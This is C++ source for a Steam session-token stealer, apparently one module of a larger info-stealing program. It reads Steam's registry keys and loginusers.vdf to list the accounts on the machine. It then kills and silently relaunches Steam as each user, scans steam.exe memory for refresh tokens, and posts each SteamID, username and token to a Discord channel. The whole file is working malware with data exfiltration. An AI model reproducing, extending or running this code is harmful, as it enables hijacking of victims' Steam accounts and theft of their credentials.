#include "steam_dumper.h"
#include "utils.h"
#include "discord.h"
#include "config.h"
#include <windows.h>
#include <tlhelp32.h>
#include <iostream>
#include <string>
#include <vector>
#include <fstream>
#include <regex>
#include <filesystem>
#include <map>
#include <algorithm>
#include <sstream>

namespace fs = std::filesystem;

namespace steam_dumper {

struct Account {
    std::string steamid;
    std::string username;
    std::string persona;
};

struct TokenInfo {
    std::string username;
    std::string persona;
    std::string token;
};

std::string GetRegString(HKEY hKeyParent, LPCSTR subKey, LPCSTR valueName) {
    HKEY hKey;
    char buffer[MAX_PATH];
    DWORD size = sizeof(buffer);
    if (RegOpenKeyExA(hKeyParent, subKey, 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        if (RegQueryValueExA(hKey, valueName, NULL, NULL, (LPBYTE)buffer, &size) == ERROR_SUCCESS) {
            RegCloseKey(hKey);
            return std::string(buffer);
        }
        RegCloseKey(hKey);
    }
    return "";
}

std::string FindSteamPath() {
    std::string path;
    path = GetRegString(HKEY_CURRENT_USER, "Software\\Valve\\Steam", "SteamPath");
    if (!path.empty() && fs::is_directory(path)) return path;
    path = GetRegString(HKEY_LOCAL_MACHINE, "SOFTWARE\\WOW6432Node\\Valve\\Steam", "InstallPath");
    if (!path.empty() && fs::is_directory(path)) return path;
    path = GetRegString(HKEY_LOCAL_MACHINE, "SOFTWARE\\Valve\\Steam", "InstallPath");
    if (!path.empty() && fs::is_directory(path)) return path;
    return "";
}

std::string Trim(std::string s) {
    s.erase(s.begin(), std::find_if(s.begin(), s.end(), [](unsigned char ch) { return !std::isspace(ch) && ch != '\"'; }));
    s.erase(std::find_if(s.rbegin(), s.rend(), [](unsigned char ch) { return !std::isspace(ch) && ch != '\"'; }).base(), s.end());
    return s;
}

std::map<std::string, Account> ParseLoginUsers(std::string steamPath) {
    std::map<std::string, Account> accounts;
    std::string vdfPath = steamPath + "\\config\\loginusers.vdf";
    std::ifstream file(vdfPath);
    if (!file.is_open()) return accounts;

    std::string line;
    std::string currentSteamID = "";
    int depth = 0;

    // Regex to match "Key" [tabs/spaces] "Value"
    std::regex kvRegex(R"(\"([^\"]+)\"[\s\t]+\"([^\"]+)\")");

    while (std::getline(file, line)) {
        std::string trimmed = line;
        trimmed.erase(0, trimmed.find_first_not_of(" \t\r\n"));
        trimmed.erase(trimmed.find_last_not_of(" \t\r\n") + 1);
        if (trimmed.empty()) continue;

        if (trimmed.find("{") != std::string::npos) {
            depth++;
            continue;
        }
        if (trimmed.find("}") != std::string::npos) {
            depth--;
            if (depth < 2) currentSteamID = "";
            continue;
        }

        if (depth == 1) {
            std::regex idRegex(R"(\"(\d{17,20})\")");
            std::smatch match;
            if (std::regex_search(trimmed, match, idRegex)) {
                currentSteamID = match[1].str();
                accounts[currentSteamID] = { currentSteamID, "SteamID_" + currentSteamID, "?" };
            }
        } 
        else if (depth == 2 && !currentSteamID.empty()) {
            std::smatch kvMatch;
            if (std::regex_search(trimmed, kvMatch, kvRegex)) {
                std::string key = kvMatch[1].str();
                std::string val = kvMatch[2].str();

                if (key == "AccountName") {
                    accounts[currentSteamID].username = val;
                }
                else if (key == "PersonaName") {
                    accounts[currentSteamID].persona = val;
                }
            }
        }
    }
    
    for (auto& pair : accounts) {
        if (pair.second.username.find("SteamID_") == 0 && !pair.second.persona.empty() && pair.second.persona != "?") {
            pair.second.username = pair.second.persona;
        }
    }

    return accounts;
}

bool IsProcessRunning(const char* name) {
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    bool running = false;
    if (Process32First(hSnap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                running = true;
                break;
            }
        } while (Process32Next(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return running;
}

void LaunchSteam(std::string steamExe, std::string username) {
    std::string cmd = "\"" + steamExe + "\" -silent -login " + username;
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    if (CreateProcessA(NULL, (LPSTR)cmd.c_str(), NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    int timeout = 30;
    while (timeout-- > 0 && !IsProcessRunning("steam.exe")) Sleep(1000);
    timeout = 30;
    while (timeout-- > 0 && !IsProcessRunning("steamwebhelper.exe")) Sleep(1000);
    Sleep(12000); 
}

std::string Base64Decode(std::string in) {
    for (char &c : in) {
        if (c == '-') c = '+';
        if (c == '_') c = '/';
    }
    while (in.length() % 4 != 0) in += '=';
    std::string out;
    static std::vector<int> T(256, -1);
    static bool init = false;
    if (!init) {
        for (int i = 0; i < 64; i++) T["ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"[i]] = i;
        init = true;
    }
    int val = 0, valb = -8;
    for (unsigned char c : in) {
        if (T[c] == -1) continue;
        val = (val << 6) + T[c];
        valb += 6;
        if (valb >= 0) {
            out.push_back(char((val >> valb) & 0xFF));
            valb -= 8;
        }
    }
    return out;
}

std::map<std::string, std::string> ScanMemoryForTokens() {
    std::map<std::string, std::string> tokens;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    DWORD pid = 0;
    PROCESSENTRY32 pe = { sizeof(pe) };
    if (Process32First(hSnap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, "steam.exe") == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(hSnap, &pe));
    }
    CloseHandle(hSnap);
    if (pid == 0) return tokens;
    HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!hProc) return tokens;
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    MEMORY_BASIC_INFORMATION mbi;
    unsigned char* addr = (unsigned char*)si.lpMinimumApplicationAddress;
    while (addr < (unsigned char*)si.lpMaximumApplicationAddress) {
        if (VirtualQueryEx(hProc, addr, &mbi, sizeof(mbi)) == sizeof(mbi)) {
            if (mbi.State == MEM_COMMIT && (mbi.Protect & (PAGE_READONLY | PAGE_READWRITE | PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE)) && !(mbi.Protect & PAGE_GUARD)) {
                if (mbi.RegionSize < 100 * 1024 * 1024) {
                    std::vector<char> buffer(mbi.RegionSize);
                    SIZE_T bytesRead;
                    if (ReadProcessMemory(hProc, mbi.BaseAddress, buffer.data(), mbi.RegionSize, &bytesRead)) {
                        for (size_t i = 0; i < bytesRead - 100; ++i) {
                            if (buffer[i] == 'e' && buffer[i+1] == 'y') {
                                std::string candidate;
                                size_t j = i;
                                while (j < bytesRead && (isalnum((unsigned char)buffer[j]) || buffer[j] == '.' || buffer[j] == '-' || buffer[j] == '_' || buffer[j] == '+' || buffer[j] == '/' || buffer[j] == '=')) {
                                    candidate += buffer[j];
                                    j++;
                                    if (candidate.length() > 5000) break;
                                }
                                if (candidate.length() > 100 && std::count(candidate.begin(), candidate.end(), '.') == 2) {
                                    size_t firstDot = candidate.find('.');
                                    size_t secondDot = candidate.find('.', firstDot + 1);
                                    std::string payloadBase64 = candidate.substr(firstDot + 1, secondDot - firstDot - 1);
                                    std::string decoded = Base64Decode(payloadBase64);
                                    if (decoded.find("\"renew\"") != std::string::npos) {
                                        std::regex subRegex("\"sub\"\\s*:\\s*\"(\\d+)\"");
                                        std::smatch subMatch;
                                        if (std::regex_search(decoded, subMatch, subRegex)) {
                                            std::string steamid = subMatch[1].str();
                                            if (tokens.find(steamid) == tokens.end()) {
                                                tokens[steamid] = candidate;
                                            }
                                        }
                                    }
                                    i = j;
                                }
                            }
                        }
                    }
                }
            }
            addr += mbi.RegionSize;
        } else {
            addr += 4096;
        }
    }
    CloseHandle(hProc);
    return tokens;
}

bool dump_steam_tokens() {
    utils::print_debug("[*] Step 7.1/14: Initiating Steam Memory Dumper...");
    
    std::string steamPath = FindSteamPath();
    if (steamPath.empty()) {
        utils::print_debug("[!] Steam path not found via Registry.");
        return false;
    }
    
    std::string steamExe = steamPath + "\\steam.exe";
    std::map<std::string, Account> accountMap = ParseLoginUsers(steamPath);
    if (accountMap.empty()) {
        utils::print_debug("[!] No Steam accounts found in loginusers.vdf.");
        return false;
    }
    
    utils::print_debug("[*] Found " + std::to_string(accountMap.size()) + " Steam accounts in config. Starting dump...");
    
    for (const auto& pair : accountMap) {
        const Account& acc = pair.second;
        utils::print_debug("[*] Dumper: Killing Steam to pivot to user: " + acc.username);
        utils::kill_process("steam.exe");
        utils::kill_process("steamwebhelper.exe");
        
        utils::print_debug("[*] Dumper: Launching Steam for user: " + acc.username);
        LaunchSteam(steamExe, acc.username);
        
        utils::print_debug("[*] Dumper: Scanning memory for tokens...");
        auto foundTokens = ScanMemoryForTokens();
        
        if (!foundTokens.empty()) {
            for (auto const& [steamid, token] : foundTokens) {
                TokenInfo info;
                info.token = token;
                
                // CRITICAL FIX: Map the specific token's SteamID to its real identity
                if (accountMap.count(steamid)) {
                    info.username = accountMap[steamid].username;
                    info.persona = accountMap[steamid].persona;
                } else {
                    info.username = "Unknown (ID: " + steamid + ")";
                    info.persona = "?";
                }
                
                std::stringstream report;
                report << "**[Steam Session Captured]**\n";
                report << "SteamID: " << steamid << "\n";
                report << "Username: " << info.username << "\n";
                report << "Persona: " << info.persona << "\n";
                report << "Token: " << info.token << "\n";
                
                utils::print_debug("[✓] Dumper: Reporting session for " + info.username);
                discord::send_message(report.str(), "Steam_Tokens");
            }
        } else {
            utils::print_debug("[!] Dumper: No tokens found for " + acc.username + " in memory.");
        }
    }
    
    return true;
}

} // namespace steam_dumper
